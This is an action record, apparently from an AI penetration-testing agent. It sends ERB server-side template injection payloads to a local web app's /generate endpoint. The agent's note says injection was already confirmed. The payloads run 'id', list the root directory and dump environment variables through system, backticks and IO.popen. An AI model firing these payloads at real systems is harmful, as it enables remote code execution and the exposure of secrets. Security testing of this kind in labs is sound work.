# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, ERB SSTI已确认(\u003c%=7*7%\u003e=49)，测试代码执行payload","directly_call_identifier":"ssti_rce_erb_payloads","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":2,"delay-seconds":0,"https":"auto","max-body-size":4096,"method":"GET","packet":"POST /generate HTTP/1.1\nHost: 127.0.0.1:4567\nContent-Type: application/x-www-form-urlencoded\nUser-Agent: Mozilla/5.0\n\nsentence={{PATH}}\u0026number=1","paths":"%3C%25%3D+system%28%27id%27%29+%25%3E\n%3C%25%3D+%60id%60+%25%3E\n%3C%25%3D+IO.popen%28%27id%27%29.read%28%29+%25%3E\n%3C%25%3D+%60ls+/%60+%25%3E\n%3C%25%3D+%60env%60+%25%3E","redirect-times":0,"timeout":10}}
```

